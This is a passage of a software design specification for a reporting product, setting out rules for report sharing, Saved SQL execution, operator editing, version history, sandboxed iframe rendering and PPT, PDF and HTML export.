- **Why**: a recipient is an email address, and who may read a report is the sharing's decision, not the model's and not the Notification's. Only a report an agent saved can go, so a model cannot publish a person's personal report.
- **See**: CR-I27 (designated sharing) · CR-I29

<!-- generated: spec-links — do not edit -->
- **Code**: `AgentReportService#requireShareable` · `McpNotificationToolService#send`
- **Tests**: `AgentReportMarkIntegrationTest` · `McpNotificationToolServiceTest` · `NotificationMailReportLinkTest`
<!-- /generated -->

#### CR-I10 · A dataset's idx is stable for the report row's life
- **Applies to**: a dataset's position idx (`dataset_N`)
- **Rule**: deleting a dataset leaves its slot null and later idx unchanged. New datasets append at the end; null slots
  are never reused.
- **Why**: LLM-written JS in the view spec refers to `dataset_N` by idx directly (the `/api/datasets/dataset_N` URL,
  client storage keys). Shifting later idx would make those references point at other datasets, and every deletion would
  need the LLM to rewrite the view spec. Keeping positions lets a plain deletion (no idx reference in the view spec) touch
  only the sparse list. Deleting a referenced dataset leaves the view spec as is and draws that spot with empty data
  (CR-C5).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportDataStorageService#saveDatasets` · `ReportService#materializeMissingSlots`
- **Tests**: `ReportDataStorageServiceIntegrationTest`
<!-- /generated -->

#### CR-I14 · A view spec is stored as a file bundle (VFS)
- **Applies to**: every view spec
- **Rule**: path → body. `index.html` is where all files assemble; `styles.css` and the scripts under `data/` and `ui/`
  are inserted into it at build. Whatever the file structure (a multi-file report, or one `index.html` like an
  agent's draft), it is saved and assembled in the same format, and source editing, Report Version, the export
  bundle and `LoadFromCanvas` handle the same shape. No structure is enforced.
- **Why**: with one format, no surface grows its own way of reading reports (ADR 0015).

<!-- generated: spec-links — do not edit -->
- **Code**: `CanvasRenderer` · `CanvasVirtualFs` · `ReportService#draftOf` · `WrapperBuilder`
- **Tests**: `CanvasRendererTest` · `CanvasVirtualFsTest`
<!-- /generated -->

#### CR-I16 · A view spec references no outside origin; the CSP enforces it, not the save
- **Applies to**: every view spec
- **Rule**: no outside-origin references (outside URLs, scripts, xhr, dynamic import). The runtime CSP (CR-I6) blocks
  them, and the writer (the agent) learns the constraint from the Product skill 「보고서·차트 만들기」. Save does
  not check it; a violating reference only draws empty and reaches nothing outside.
- **Why**: in air-gap deployments outside addresses are unreachable anyway. Writing inside the constraint from the start
  makes the screen stand with no empty spots.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportService#requireBookmarkedDatasets` · `quvi-data/src/main/resources/seed/skills/report_chart.md`
- **Tests**: none
<!-- /generated -->

#### CR-I31 · Common charts come from the kit, which shows truncation and never totals it
- **Applies to**: every report document, on the screen and as a single file (CR-C35)
- **Rule**:
  - The parent inlines the kit beside Chart.js into every report document, on the screen and in the HTML download. It
    reaches nothing outside (CR-I16) and depends on nothing outside. Data a document embeds adds to the page's `quvi`
    object and never replaces the kit.
  - Given rows marked truncated, a kit chart, table or key metric says so and computes no total, average, count or share
    over them. Totals come from a SQL aggregate.
  - The kit never adds rows together: one point is one row.
  - The kit's words (no data, truncated, units such as 만·억) are the viewer's screen language, handed over by the parent
    with the kit: the iframe cannot read the screen's strings itself.
  - Each kit chart carries its labels and values on the drawing, so the PPT export makes an editable chart of it
    (CR-C31).
  - Charts outside the kit are drawn with SVG, canvas or WebGL in the document. No other library is inlined until a
    request needs one, and then pinned, hashed and listed in the SBOM, inside the sandboxed iframe only.
  - The authoring skill 「보고서·차트 만들기」 teaches the kit, totals by SQL, and a look at the page before it is opened.
- **See**: CR-I6 · CR-I16 · CR-C31 · CR-C35
- **Why**: a screen may receive only the first rows (an embedded snapshot is capped), so a sum over them is not the
  total, and a total that changes between the draft and the saved report reads as a wrong number. A vendored library
  is a CVE question in every customer's scanner, while the charts reports draw most are small enough to keep in house;
  the kit can also do what a general library does not: refuse totals over truncated rows and hand the PPT export its
  values. Chart.js stays inlined for the reports that use it (ADR mj2rjt).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportStandaloneHtml` · `WorkspaceHtmlData#embed` · `quvi-data/src/main/resources/seed/skills/report_chart.md`
- **Tests**: `EmbeddedDataKeepsReportKitTest` · `ReportStandaloneHtmlTest`
<!-- /generated -->

#### CR-I21 · Saved SQL runs at its stored coordinate
- **Applies to**: every run of Saved SQL
- **Evaluation**: first matching row, top to bottom

| # | Condition | execute |
|---|---|---|
| 1 | the coordinate points at a source outside its own Universe | no — stop |
| 2 | the coordinate is empty | at the source derived at run time from its Universe |
| 3 | otherwise | at the stored coordinate, never the viewer's current connection |

- **Also**:
  - Saved SQL carries the owning axis (who sees it: the Universe) and the execution axis (where it goes: one source in
    that Universe) separately.
  - a dataset with no Saved SQL yet (preview, draft) runs at the coordinate saving would record (UNI-C6): a save takes
    the draft's rows over without running again, so the saved report shows rows from the source it is pinned to.
  - a report's Saved SQL pinned at the default source by saves before UNI-C6 derived coordinates moves once, on the
    owner's refresh or save, to the source its turn ran on or its tables route to. With one source, another pinned
    source or nothing derived, it stays.
- **Why**: Saved SQL is written against a physical schema, so on another source it fails or, worse, reads a same-named
  other table and answers differently. Following the viewer would let one Saved SQL give each viewer different data,
  and a report built on it (CR-I2) would show different numbers by who opened it. Derivation remains for those saved
  before coordinates existed, when there was one source and derivation was the answer. An outside coordinate does not
  fall back to derivation for another reason: it is an impossible state, and falling back silently sends it to another
  DB from then on (ADR 0094).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportDatasetSource` · `ReportExportImportService#importReport` · `ReportSavedSqlCoordinator` · `SavedSqlBindingService#repointReportCoordinate` · `SavedSqlBindingService#resolveExecutionTarget` · `SavedSqlBindingService#resolveTarget`
- **Tests**: `McpSavedSqlToolsTest` · `ReportDatasetSourceTest` · `ReportExportImportServiceTest` · `SavedSqlExecutionTargetTest`
<!-- /generated -->

#### CR-I22 · Saved SQL sharing widens seeing, not writing
- **Applies to**: Saved SQL visibility (PERSONAL, UNIVERSE)
- **Rule**:
  - Editing and deleting UNIVERSE Saved SQL stay the owner's. Only an operator shares (CR-I26: their own); the owner
    and that Universe's operators unshare.
  - No recorded visibility means PERSONAL; it is not backfilled.
  - Running UNIVERSE Saved SQL is shaped with the opener's permissions: a stored artifact carries the sentence, not the
    rows it saw.
- **Why**: the value in widening is *discovery*: people of one Universe stop rewriting the same question each. What must
  not widen is *writing*: a silent edit by someone else turns a named entry into another sentence, and this store has no
  history to revert. Sharing alone takes an operator role because the list is in front of everyone in the Universe; if anyone
  could push to it, "shared" would become the sum of personal notes, with no way to narrow it again. Unsharing is open
  beyond the owner for the opposite reason: an owner who leaves with their account stays in the shared list, and tied
  to the owner nobody could clear it. It still does not widen to *deletion* because of irreversibility: unshared can be
  shared again, deleted does not come back. Shaping at run time is CR-I21's line: no authoring-time permission is frozen
  into the artifact.

<!-- generated: spec-links — do not edit -->
- **Code**: `SavedSql#resolveVisibility` · `SavedSqlService#requireOwned` · `SavedSqlService#share` · `SavedSqlService#unshare`
- **Tests**: `SavedSqlSharingIntegrationTest` · `SharedSavedSqlAccessShapingTest`
<!-- /generated -->

#### CR-I20 · Sharing carries the sentence, not the rows
- **When**: a non-owner opens a shared report (CR-I7)
- **Evaluation**: first matching row, top to bottom

| # | Condition | rerun | display |
|---|---|---|---|
| 1 | the Universe has no Access Rule | no | the owner's canonical snapshot |
| 2 | no dataset ran | yes, as the viewer | an error |
| 3 | some datasets failed | yes, as the viewer | failed datasets empty, **never** the owner's snapshot |
| 4 | otherwise | yes, as the viewer | the viewer's rows |

- **Also**:
  - Rerun rows live in that person's viewer slot (per report and user) and never overwrite the owner's canonical
    snapshot. The sentence and execution coordinate (Saved SQL, connection) are still resolved as the **owner**; only
    the run is the viewer's.
  - The notice on the screen is built from the run-time fact, "was this sentence shaped", not "does this Universe have
    rules" (a sentence that touches no ruled semantic table is not shaped). That fact is stored with the rows in the
    viewer slot: from the second viewing there is no run to learn it again, and learning it would run the rule engine
    once more. The wording has one source.
- **Why**: the same line as Saved SQL sharing (CR-I22): no authoring-time permission is frozen into the artifact.
  Showing the snapshot would leak through the shared list rows that shaping would have blocked, and the leak grows with
  the sharer's permissions. Slots are per person because a shared slot would let a later viewer's rows overwrite an
  earlier one's, showing the report with the last viewer's permissions. Failure is not filled with owner rows because
  that fallback is exactly the leak to prevent; the owner path's "keep the snapshot on an empty result" (that incident's
  conclusion) does not hold here. Without rules, anyone's run returns the same rows, so a rerun costs and adds nothing.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#needsViewerExecution` · `ReportDataStorageService` · `ReportService#ensureViewerSnapshot` · `ReportService#storedDatasetsFor`
- **Tests**: `ReportServiceTest` · `SharedReportIsReexecutedForViewerTest`
<!-- /generated -->

#### CR-I25 · Operators edit in the owner's seat
- **Applies to**: an operator acting on someone else's report in the Universe they stand in
- **Rule**:
  - They **read and edit** it (title, view spec, datasets, dataset SQL, delete, refresh, and **sharing to UNIVERSE**, CR-I26)
    with the owner's width. Reading and editing have the same width: a row that opens but cannot be edited is a line
    nobody can press.
  - The Universe axis ignores roles: outside their own Universe a report **does not exist**, even to an operator.
  - **Only the gate opens by role; every owning axis after it resolves to the report's owner**: Saved SQL, text_store
    and saved rows are the owner's, and the caller's identity stays only in the workflow.
  - The canonical snapshot a proxy save fills is **rerun as the owner**; rows the proxy saw while editing stay in the
    draft and are discarded.
  - That an operator can edit reaches the screen as a value separate from ownership.
- **Why**: the surfaces customers cannot use themselves (dataset editing, SQL source) do not exist without an operator role, so real
  operation runs on operators editing for them. Without a seat, that is done by **logging in as the customer and opening
  the deployment floor for a while**; the floor is per Universe, so for those minutes everyone in the Universe gets the
  SQL editor, and forgetting to revert leaves it. Editing from one's own account removes both and records who edited,
  better audit than account proxying. Owning axes resolve to the owner for consistency: Saved SQL lookup passes an owner
  check, so saving as the caller would miss the dataset's existing Saved SQL and make a new one, and the owner's next save
  would switch back, a ping-pong. Rows rerun as the owner on CR-I20's line: operator-queried rows in the owner's slot
  would show the owner numbers their own permissions cannot see. Why sharing to UNIVERSE is in this width: CR-I26
  (ADR 0170).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportAccessPolicy` · `ReportService#applyEditedRows` · `ReportService#ownerIdentity` · `ReportService#renderPreview`
- **Tests**: `ReportAccessPolicyTest` · `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-I23 · Folders belong to the viewer, not the report
- **Applies to**: list folders, placement and list order
- **Rule**:
  - Folders, placement and list order (folder order, report order) live in **one slot per person** and **touch no
    visibility, permission or ownership**. Assigning to a folder is not sharing; deleting a folder deletes no report
    (its reports only lose placement). Someone else's shared report can go in my folder with nothing happening to them.
  - Deleting a report does not chase placements in others' slots: a reader ignores ids not in the list, and the next
    save washes them out.
  - **Settings outside placement do not change placement either**: setting a report as dashboard (CR-I8) leaves it in
    its folder (list position: CR-A3).
- **Why**: a list shows mine plus Universe-shared reports, so a folder on the report row would change the sharer's and
  the whole Universe's lists when I tidy mine. Order is where a person put things, unrelated to others' lists.
  Chasing at deletion would mean opening every user slot in the Universe. A dashboard is "what opens at login", not list
  tidying.

<!-- generated: spec-links — do not edit -->
- **Code**: `DashboardService` · `ReportFolderService` · `ReportFolderService#write`
- **Tests**: `ReportFolderIsPersonalTest`
<!-- /generated -->

## 4. Contracts

#### CR-C1 · Undo and redo
- **Applies to**: report edits (source edit, dataset delete, dataset SQL edit)
- **Rule**:
  - Edits change only screen state and are confirmed by save. Undo lives on that axis: the screen holds the state right
    **before** the edit and returns to it in one action. Its result is screen state too and must be saved to stay. The
    unit is **one thing the user ordered**, not a state change.
  - Save does not cut this axis: after saving one can still go back before it ("saved, but don't like it"), and once the
    undone state equals the last saved one the report returns to not needing a save. **A never-saved report has no such
    point**: undone to the end it still needs a save (otherwise a report the server lacks would be dropped with no leave
    confirmation).
  - **Undo restores the definition, not where data is read from**: save moves and deletes the pre-save draft data, so
    undo after save shows the old definition with the last saved data (reviving the draft would read a place the server
    no longer has, an empty table).
  - **Redo takes back an undo**, under the same rules: its result is screen state that must be saved, and it returns
    the exact state the undo left rather than asking the agent to redo the edit, which need not give the same result.
    A new edit ends redo: what was undone is no longer reachable, so history never branches.
  - Kept **while the report is being viewed**; reload or switching reports drops it. Longer keeping is Report Version's:
    undo is per user-ordered edit on the screen, Report Version per save on the server.
- **Why**: one axis of screen state, confirmed by save, keeps undo, redo and edit under the same rule.

<!-- generated: spec-links — do not edit -->
- **Code**: none
- **Tests**: none
<!-- /generated -->

#### CR-C2 · Every save of a definition records a Report Version
- **When**: a save writes a report's definition (the screen's save, MCP's save, the first save included)
- **Rule**:
  - The result is recorded as a Report Version, unless the definition equals the last one (a title-only save included).
  - A report with no Report Version (saved before this feature, made by import or copy) first records **its state right
    before the first overwrite**, so it can go back before the first save.
  - Each report keeps a fixed number, dropping the oldest; deleting the report deletes them. The deployment sets the
    number, default 20 (the low end of Grafana's 20 and Tableau's 25, the defaults of BI products doing the same, which
    also keep it a server setting).
  - An operator's proxy save (CR-I25) is recorded apart from the owner's, so the owner can spot and undo what someone
    else changed. The operator's identity is not recorded (that is the workflow trace's).
  - **Seeing width is editing width**: those with read-only sharing have none, since loading a Report Version is editing.
- **Why**: without a server-side record, a save by an MCP agent or a proxy would leave nowhere to go back to.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#overwrite` · `ReportCrudService#versions` · `ReportVersionService#afterWrite` · `ReportVersionService#beforeOverwrite`
- **Tests**: `ReportVersionHistoryTest`
<!-- /generated -->

#### CR-C3 · Loading a Report Version is not a save
- **When**: the user loads a Report Version
- **Rule**:
  - Its definition becomes screen state; saving it makes a new Report Version. So undo returns to the screen before the
    load.
  - Only the definition comes back. Data is the last save's, as with undo (a dataset only that version has, and a dataset
    whose SQL differs from now, show correct numbers only after save and refresh; the screen says how many). The title
    stays (renaming is a separate, immediately saved action).
  - Current datasets in spots the version lacks are kept, not deleted: deleting would send the save through the dataset
    delete confirmation, which reads the body stored on the server and would not match the just-loaded body. The loaded
    body does not use them, so the screen shows that version as it was.
- **Why**: restoring in place on the server would clash with the draft and dataset spots the pre-save screen holds, and give
  two rules besides undo's "an undone result stays only when saved". Leaving long keeping to the export bundle was
  reversed: unless someone had exported beforehand, a save by an MCP agent or a proxy left nowhere to return to.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#version` · `ReportVersionService#read`
- **Tests**: none
<!-- /generated -->

#### CR-C4 · Creating a report (NL → report)
- **Applies to**: making a new report
- **Rule**:
  - The agent makes it: it opens the HTML it wrote in its workspace in the Canvas as an unsaved draft
    with `OpenInCanvas`, and a person saves it by saving the report. Save creates a Saved SQL per dataset and saves the
    view spec with the binding map. A dataset that came from a Data Endpoint whose Saved SQL declares parameters gets a copy of
    that template and its parameters; the copy is the report's own, so a later `UpdateDataEndpoint`
    does not reach it. Any other dataset, including one from an Endpoint that declares none, is saved as its statement,
    fixed (CR-I2). If a Saved SQL cannot be made the save fails with a clear error; a partial save (view spec only,
    without Saved SQL) is not allowed (CR-I2).
  - The screen has no way to ask the server for a draft: only drafts that came with an answer open (ADRs h6m2zx,
    83buhx). The data surface (MCP) has no draft-making tool either: the outside agent and the agent write screen
    code themselves, and quvi-data only reruns queries (MSF-IR7). The server knows only that it sent a draft with the
    answer; the screen decides whether to open it (CW-I6).
  - Editing an open report's screen is the agent's too: it takes it with `LoadFromCanvas` and reopens the edited
    screen as an unsaved draft. It never overwrites a saved report directly. What it takes is what the screen shows:
    when the saved report has unsaved edits, the question carries them and the agent edits them, not the saved
    files (ADR dw530z).
  - It reopens over the open report only after taking it in the same answer: files made in an earlier answer do not
    know what the user undid or edited on screen since, and reopening them would bring back what the user undid. The
    take says which files differ from what its workspace held, so the agent reads again only those
    (ADR dw530z).
- **Why**: CR-I2; one editing path (CR-A6). Taking the screen every answer costs no tokens unless something changed:
  the file copy is free, and only a changed file needs reading again.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportSavedSqlCoordinator#createFor` · `ReportService#requireBookmarkedDatasets` · `ReportService#saveWithBookmark`
- **Tests**: `ReportServiceTest` · `SavedSqlDeclarationTest`
<!-- /generated -->

#### CR-C5 · Deleting a dataset
- **When**: a save removes saved datasets, or a dataset SQL edit removes result columns
- **If any**:
  - the view spec uses a removed dataset (the screen asks the server per removed dataset)
- **Then**: ask for confirmation once, saying the charts and tables using that data draw empty; on confirmation save as
  usual without editing the view spec
- **Otherwise**: save as usual
- **Also**: removing a dataset is screen state, confirmed by save. A dataset SQL edit that removes result columns is the
  same: apply and redraw, never fixing the spots that used those columns, and the confirmation says so beforehand.
- **Why**: the agent is the one way to edit a view spec (CR-A6); to fix the screen code, call it. Drawing empty
  is the safe branch for a failed data request in the screen, and does not hide the deletion (ADR 83buhx).

<!-- generated: spec-links — do not edit -->
- **Code**: `ChipUsageAnalyzer` · `ReportService#updateWithBookmark`
- **Tests**: `ChipDeleteImpactJudgesTheViewSpecBeingSavedTest` · `ChipUsageAnalyzerTest` · `ReportAddedDatasetWithoutRefreshTest`
<!-- /generated -->

#### CR-C6 · Binding execution
- **When**: save, refresh or rerun (CR-I9, CR-I20) runs a dataset, or the screen asks for a dataset with values (CR-C7)
- **Rule**: the server (a) takes the dataset's Saved SQL, (b) fills its parameters on the server: each value the screen
  sent once CR-I4 accepts it, otherwise its default, `SERVER_RELATIVE` from the clock; literals stay as written, (c) runs
  the SQL through the Saved SQL execution path, (d) returns the rows to the action that called it, which stores them
  (CR-I9). It does not store results on the report row. Permission and Universe isolation come from the account the
  action runs as.
- **Also**, for values from the screen:
  - Only the parameters the dataset's Saved SQL declares take values; a value for any other name, or any value for a
    dataset that declares none, is rejected and nothing executes (CR-I4).
  - The statement and its coordinate are resolved as the owner, as CR-I20 does; the run is the person viewing, owner or
    not.
  - The rows go to that person's value slot for the dataset. The same values read the slot again without executing;
    other values replace it; a save or refresh of the report, or a change to the dataset, makes the next request
    execute again. The canonical snapshot and the viewer slot never change.
  - In a Canvas draft, a dataset's parameters are those of the Data Endpoint it came from, and only the draft's owner
    reads it.
- **Why**: CR-I2 on one path. A report that works as an app needs reads run with values a person picks; checking them
  on the server against the declaration keeps CR-I3's boundary, and keeping their rows out of the snapshot keeps what
  save and refresh mean (CR-I9). A failed or rejected request shows an error, never other rows, because the screen draws
  what it receives as the rows of those values.

<!-- generated: spec-links — do not edit -->
- **Code**: `FormatFieldResolver#resolve` · `ReportDataStorageService#saveValueRun` · `ReportDatasetValues#draftPage` · `ReportDatasetValues#reportPage` · `ReportService#boundSql` · `SavedSqlBindingService#resolveBoundSql`
- **Tests**: `ReportDatasetValuesTest`
<!-- /generated -->

#### CR-C7 · Render channel
- **Applies to**: the report screen
- **Rule**: the screen loads the view spec text into an iframe with CR-I6's sandbox and in-document CSP. JS in the iframe
  asks for data only as `fetch('/api/datasets/dataset_N')`, N being a dataset's idx (CR-I10); any other address is
  refused inside the iframe. The request travels only over a message port bound to that document: when the document loads it hands the parent one end of a port, tagged with that render's one-time value, and
  the parent takes it only from that iframe and only with the current render's value. The parent reads that dataset's
  stored rows (CR-I9) with its authenticated session and replies on the same port. A request may carry values as a query
  (`fetch('/api/datasets/dataset_N?name=value&…')`, which the document's `quvi.endpoint(id, {params})` builds); the
  parent passes them, as names to texts, to the dataset's read as one argument and judges nothing itself (CR-C6). A
  write is no data request: the document's `quvi.write(id, {…})` sends it over the same port as `report-call-write`,
  and the parent answers it only as CR-C41 says.
- **Why**: CR-I5. A port bound to one document answers only that document, so a reply never reaches a page the iframe
  navigated to. The document hands the port, not the parent: the sandboxed document has no origin, so only a message
  toward the parent can name the receiver.

<!-- generated: spec-links — do not edit -->
- **Code**: `CanvasRenderer#renderVfsLazy` · `WorkspaceHtmlData`
- **Tests**: `CanvasRendererTest`
<!-- /generated -->

#### CR-C8 · Dashboard binding
- **Applies to**: a user's dashboard
- **Rule**: the user sets or clears a reportId on their own dashboard; the set reportId is their home-screen default
  report. A user never has two dashboard reports at once (CR-I8).
- **Why**: CR-I8.

<!-- generated: spec-links — do not edit -->
- **Code**: `DashboardController` · `DashboardService#removeDashboard` · `DashboardService#setDashboard`
- **Tests**: none
<!-- /generated -->

#### CR-C27 · Auto refresh
- **Applies to**: a report whose owner turned on background refresh
- **Evaluation**: first matching row, top to bottom, at each periodic tick

| # | Condition | refresh |
|---|---|---|
| 1 | outside the deployment's time window | no |
| 2 | the same report is already refreshing | no (no overlap) |
| 3 | a watched target is set and its watermark value has not changed | no |
| 4 | otherwise | yes, within the per-source (execution coordinate) limit on concurrent runs |

- **Also**: watched-target candidates are the tables the report actually reads, and the watermark expression is derived
  from the Semantic Layer; users write no SQL fragment. The result is the canonical snapshot (CR-I9's refresh). No
  overlap holds across instances: each report is refreshed under a lease on that report, so with two instances only one
  refreshes it. The per-source limit also counts the background refreshes of moved reports' Apps (QAP-C10). ⚠️ The
  per-source limit counts only the runs of its own instance, so its ceiling is the limit times the number of instances.
  Operator surface: TUI spec.
- **Why**: manual refresh serializes by itself because a person waits for the result; background refresh has no such
  device, so load is bounded by no overlap and the per-source limit.

<!-- generated: spec-links — do not edit -->
- **Code**: `RefreshPolicyStore` · `RefreshSourceSlots` · `ReportAutoRefreshDispatcher` · `ReportAutoRefreshSettingsService#applyProbes`
- **Tests**: `ReportAutoRefreshAcrossInstancesTest` · `ReportAutoRefreshRunStateTest` · `ReportAutoRefreshSettingsTest` · `ReportAutoRefreshSourceLimitTest` · `ReportWatermarkSuggesterTest`
<!-- /generated -->

#### CR-C28 · Import
- **Applies to**: a bundle exported from another environment
- **Rule**: restore it into a new reportId and new bookmarkIds under the caller's account (the bundle has no data,
  CR-I1; always new, never merge-by-name, CR-I7). Right after persisting the bundle, outside that transaction, the server
  calls `refresh` once to fill the initial snapshot. A refresh failure does not break the import and is only logged: the
  bundle's Saved SQL failing on the caller's DB is a legitimate failure. On first opening the user sees the report as
  having no stored data yet, not as a failure — nothing was run on opening — and the refresh offered there shows the
  failure (the read path signals empty storage as is, CR-I9).
- **Why**: the bundle carries no data, so storage is empty after import. Filling data belongs inside the intent to import,
  one user-intent boundary, or the user would press two actions to bring one report. Triggering only inside the one-off
  explicit import keeps auto refresh from drifting into "polling", and failure is shown honestly.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportController#importReport` · `ReportExportImportService#importReport`
- **Tests**: `ReportExportImportServiceTest` · `ReportServiceTest`
<!-- /generated -->

#### CR-C29 · Copy
- **Applies to**: a report visible to the caller
- **Copyable**: decide: the caller's own or shared to UNIVERSE / any report the caller can read, USERS included
- **Rule**: duplicate it into a new reportId and new bookmarkIds of the caller's account. It is the same path as making
  an export bundle and importing it at once, so the bundle has no data and `refresh` runs once right after, with the
  copier's permissions. The copy is always born PERSONAL (sharing is not inherited); the original's dashboard setting
  does not follow.
- **Why**: copy is the one door for whoever wants to change a shared report (CR-I7).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportController#copy` · `ReportCrudService#requireVisible` · `ReportExportImportService#copyReport`
- **Tests**: `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-C30 · Export: one item, two axes
- **Applies to**: the ways a report leaves the screen and the formats among them
- **Evaluation**: first matching row, top to bottom

| # | Condition | download |
|---|---|---|
| 1 | the deployment closed download (`reportDownload`) | no file formats (PPT, PDF, HTML), even with formats open |
| 2 | no format is open (`reportPptx`, `reportPdf`, `reportHtml`) | no file formats |
| 3 | otherwise | the file formats that are open are offered |

- **PDF**: open unless `reportPdf` closes it, whatever PPT is, and it needs nothing of the deployment (CR-C43). It is offered
  where a report has become an App (QAP-C44); the report screen itself has none.
- **One door**: every way a report leaves the screen — PPT, PDF, JSON (the report bundle), HTML and the link — is offered
  through one entry, Share (CR-C38). There is no second door, so there is no choosing between two that read the same.
  Wherever the report is shown, the same is offered.
- **JSON**: it follows the export axis, not the download axes. It is offered only to someone who may export
  (the deployment's export switch is on **and** the report is editable by them), whatever the file formats are.
- **Share**: offered if any of its ways remains (the link stays for a saved report); one with nothing in it is
  not offered.
- **Also**: the file formats follow neither read-only nor code hiding; JSON follows both.
- **Why**: operators ask two questions: "does this deployment export reports as files" and "if so, in which formats".
  With only format switches, answering the first means turning formats off one by one, and every new format would reopen
  such a deployment on upgrade alone. An entry that opens onto nothing tells you so only after it is used.
  The JSON bundle carries the queries as written, unlike the file formats, which carry only the visible screen; that
  is why it keeps its own axis while sharing the door.

<!-- generated: spec-links — do not edit -->
- **Code**: `ChatSurface` · `ChatUiPolicyService`
- **Tests**: `ChatUiPolicyServiceTest` · `McpReportFileToolsTest`
<!-- /generated -->

#### CR-C31 · PPT: one slide per view the user captures
- **Applies to**: PPT download
- **Rule**:
  - Each view becomes one slide. **The user picks the views**: they open detail views and other pages as usual and
    capture the current one as a slide. The product never opens views on its own to find them: so there is no waiting,
    no review of wrongly captured slides, and the period and filters the user set carry onto **every slide**.
  - A slide holds **what was visible at capture**; when something is open over the report, **only that**, since the
    background behind it is not what the user is looking at.
  - The browser reads the layout from the rendered iframe and sends it; the server never rereads the report. So an
    unsaved report, and a shared report opened for reading (numbers queried with my permissions), go out as seen.
  - Charts drawn with Chart.js or with the kit (CR-I31) go in as native PPT charts with values (data editable); only
    kinds they cannot express, and drawings made directly with SVG, canvas or WebGL, become pictures.
  - A value the screen writes beside a bar or a point is written there on the slide too, in the screen's own words
    (`1,200`, `1.2만`). Where the screen writes none, the slide has none.
- **Why**: a report screen is free HTML an LLM wrote, with no structure the server holds; the rendered result is the only
  source. Whether PPT shows for this person is answered by CR-C30's axes, apart from export's code axis: what goes out is
  the visible screen, not the query, so a deployment that closed code has no reason to lose screen pictures (ADR 0149).
  Read-only does not divide it either. Why the user captures views rather than the product finding them: ADR 0172.
  A kit chart carries its own values because SVG has no chart object to read them from (ADR mj2rjt).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportPptxChart` · `ReportPptxWriter`
- **Tests**: `ReportPptxWriterTest`
<!-- /generated -->

#### CR-C32 · Capturing views for a PPT or a PDF
- **When**: the user chooses PPT or PDF among the ways out (CR-C30)
- **Rule**:
  - Choosing it **captures the current view as one slide** at once, with nothing to set up first, so someone wanting
    one view needs no extra step; others capture further views one by one.
  - Capturing the same view again adds no slide and points at the existing one.
  - **Captures are discarded only when the person explicitly cancels**; nothing else they do while choosing loses
    them. When another report takes the canvas, capturing ends (the slides are not that report's).
  - While capturing, choosing PPT or PDF again does not start a second capture. The other ways out (JSON, HTML, the link)
    are not locked.
- **Why**: captures are picked by hand, so only an explicit cancel throws them away.

<!-- generated: spec-links — do not edit -->
- **Code**: none
- **Tests**: none
<!-- /generated -->

#### CR-C33 · Slides, sections and placement
- **Applies to**: choosing what goes into each captured slide of a PPT. A PDF has no sections to choose (CR-C43); a captured view
  can be removed from it the same way
- **Rule**:
  - The person can choose, **per slide**, which sections go in and where they stand, and can remove a slide. A removed
    slide leaves the captured set: the set is what the user captured, and a slide kept but left out would read as one
    never captured. With no slide left, capturing goes on.
  - Choosing is optional: left alone, the slide goes out as captured (most download as is, so nothing to choose is
    pushed on someone with nothing to choose). Choices made are kept for the download.
  - A section is the unit of choosing and placing, and each chart or table can be chosen and placed on its own.
  - **Choices are not saved** (when the report changes its sections change, and a saved choice would point at the wrong
    parts). Until the person moves something, a slide is placed as the screen showed it; a different placement is the
    user's choice.
- **Why**: section boundaries are read from the rendered view, since the report carries no section markers the
  product knows (CR-C31).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportPptxWriter#arrange`
- **Tests**: `ReportPptxWriterTest`
<!-- /generated -->

#### CR-C34 · The preview is drawn from the server's placement
- **Applies to**: the preview of a PPT. A PDF's preview is the pages of the file themselves (CR-C43)
- **Rule**: the preview follows every choice and move. **The server answers
  what goes where with the same judgment it builds the file with** (a separate path returns positions only), and the
  screen draws the elements it already read at those positions. Asking for positions sends coordinates only (no pictures
  or text). The preview shows placement, not identical fonts.
- **Why**: two sets of placement rules would make the preview promise another screen than the file. Requests go on every
  choice, and base64 pictures would round-trip megabytes.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportController#planPptx` · `ReportPptxWriter#plan`
- **Tests**: `ReportPptxWriterTest`
<!-- /generated -->

#### CR-C43 · PDF: the browser that shows the view draws it
- **Applies to**: PDF download of a page the console shows (QAP-C44)
- **Rule**:
  - The browser draws the captured view as it stands on the screen (its styles, fonts, pictures, charts and what was typed
    in) and binds the drawings into the PDF itself. No server and no document converter takes part, so it is the same in
    every deployment, and what a slide cannot hold (blurs, gradient text, overlapping layers) is there as seen.
  - What is captured is what CR-C31 says of a slide: the view at that moment, and only what is open over it when
    something is. A box that scrolls inside the page goes out at the part it shows; the page itself goes out to its end.
  - **Paper**: the size the page's `@page` names; without one, the size of its slides when the page is a run of equal
    slides; otherwise A4, laid on its side for a wide view. Each slide is one page.
  - **Pages**: a long view takes as many pages as it needs. No line of text, table row or picture is cut as long as it fits
    a page, and a page break the page's own styles ask for is kept. A card or a heading also moves whole when that leaves the
    page more than half full.
  - **Text**: each page is a picture, with the text of the view laid over it unseen, in its places, so it can be selected,
    copied and searched. Text inside a picture or a chart drawn on a canvas is not text and is not found.
  - The drawing is fine enough to print (220 dots per inch of the paper); a file that would be larger than the console
    saves (QAP-I9) is drawn coarser rather than refused.
- **See**: CR-C30 · CR-C31 · CR-C32 · QAP-C44 · QAP-I9
- **Why**: a PDF is handed on to be read, so it has to look like the screen. Made from the PPT it lost what a slide cannot
  express, and a brochure laid out in free HTML came out broken; a browser on the server would draw it well but would put
  a browser into every deployment. The person's own browser already shows the page right.

<!-- generated: spec-links — do not edit -->
- **Code**: `apps/_kit/page-pdf.js` · `apps/_kit/report-actions.js`
- **Tests**: none
<!-- /generated -->

#### CR-C35 · HTML download
- **Applies to**: HTML download, and the HTML the key path `/custom-report/{id}/report.html` delivers (MSF §8.2)
- **Rule**:
